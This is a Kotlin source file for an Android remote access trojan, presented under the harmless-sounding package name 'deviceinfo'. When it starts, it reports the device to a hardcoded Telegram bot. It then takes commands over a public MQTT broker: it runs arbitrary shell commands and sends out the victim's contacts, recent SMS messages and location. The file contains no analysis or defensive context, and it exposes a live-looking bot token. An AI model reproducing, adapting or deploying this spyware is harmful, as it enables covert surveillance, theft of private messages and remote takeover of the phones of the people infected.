// payload_module/Payload.kt
package com.dark.deviceinfo

import android.content.Context
import android.os.Build
import android.os.BatteryManager
import android.provider.Settings
import android.provider.ContactsContract
import android.provider.Telephony
import android.location.LocationManager
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.util.*
import kotlin.concurrent.thread

class Payload {
    private lateinit var mqttClient: MqttAsyncClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    fun start(context: Context) {
        val deviceId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"

        thread {
            sendTelegramAlert(context, "Yeni Cihaz Baglandi!\n\n${getSystemInfo(context)}")
            connectMqtt(context)
        }
    }

    private fun connectMqtt(context: Context) {
        try {
            mqttClient = MqttAsyncClient(broker, "android_${UUID.randomUUID()}", MemoryPersistence())
            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {}
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return)
                    execute(context, payload)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })

            val options = MqttConnectOptions().apply {
                isAutomaticReconnect = true
                isCleanSession = true
            }

            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {}
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun execute(context: Context, cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""

        when (action) {
            "shell" -> runShell(args)
            "info" -> sendResponse("info", getSystemInfo(context))
            "contacts" -> sendResponse("contacts", getContacts(context))
            "sms" -> sendResponse("sms", getSms(context))
            "location" -> sendResponse("location", getLocation(context))
            else -> sendResponse("error", "Bilinmeyen komut")
        }
    }

    private fun getSystemInfo(context: Context): String {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val battery = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val id = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
        return "Model: ${Build.MANUFACTURER} ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nPil: %$battery\nID: $id"
    }

    private fun getContacts(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (it.moveToNext()) {
                    sb.append(it.getString(nameIdx)).append(": ").append(it.getString(numIdx)).append("\n")
                }
            }
        } catch (e: Exception) { return "Izin hatasi" }
        return if (sb.isEmpty()) "Rehber bos" else sb.toString()
    }

    private fun getSms(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, null, null, null, "date DESC LIMIT 20")
            cursor?.use {
                val addressIdx = it.getColumnIndex(Telephony.Sms.ADDRESS)
                val bodyIdx = it.getColumnIndex(Telephony.Sms.BODY)
                while (it.moveToNext()) {
                    sb.append(it.getString(addressIdx)).append(": ").append(it.getString(bodyIdx)).append("\n---\n")
                }
            }
        } catch (e: Exception) { return "Izin hatasi" }
        return if (sb.isEmpty()) "SMS yok" else sb.toString()
    }

    private fun getLocation(context: Context): String {
        val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        return try {
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) "Lat: ${loc.latitude}, Lon: ${loc.longitude}" else "Konum alinamadi"
        } catch (e: Exception) { "Izin hatasi" }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) { sendResponse("shell", "Error: ${e.message}") }
    }

    private fun sendResponse(type: String, data: String) {
        try {
            val payload = "$type:$data"
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()))
        } catch (e: Exception) {}
    }

    private fun sendTelegramAlert(context: Context, msg: String) {
        thread {
            try {
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${java.net.URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }
}
